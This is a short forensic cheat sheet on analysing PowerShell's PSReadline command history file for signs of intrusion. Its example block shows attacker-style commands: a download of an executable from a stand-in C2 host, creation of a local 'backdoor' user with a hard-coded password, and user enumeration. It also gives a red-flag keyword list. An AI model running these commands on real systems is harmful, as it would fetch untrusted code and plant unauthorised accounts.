# PowerShell Command History Analysis

## History File Location

```
C:\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

Plain text file, auto-created by PowerShell

---

## Key Features

✅ Records every command typed
✅ Updates immediately on Enter
✅ Survives system reboot
✅ Separate file per user
✅ Plain text (easy to read)

❌ No command output
❌ No script content (only script path)
❌ Can be manually deleted

---

## What It Shows

```powershell
# Example history file commands
Get-ChildItem
Get-Content secrets.txt
Get-LocalUser; Get-LocalGroup
Invoke-WebRequest http://c2.com/a.exe -OutPath C:\Temp\a.exe
New-LocalUser -Name backdoor -Password (ConvertTo-SecureString "P@ss123" -AsPlainText -Force)
```

---

## Red Flags

- File downloads: `Invoke-WebRequest`, `DownloadFile`
- User enumeration: `Get-LocalUser`, `Get-LocalGroup`
- Remote access: `Get-WmiObject`, `Invoke-Command`
- Script execution: `powershell .\script.ps1`
- Registry access: `Set-ItemProperty` HKLM paths
- Scheduled tasks: `New-ScheduledTask`

---

## Analysis Tips

1. Check all user history files
2. Look for suspicious commands
3. Correlate with Sysmon/Event logs
4. Check timestamps
5. Search for known malware/C2 tools

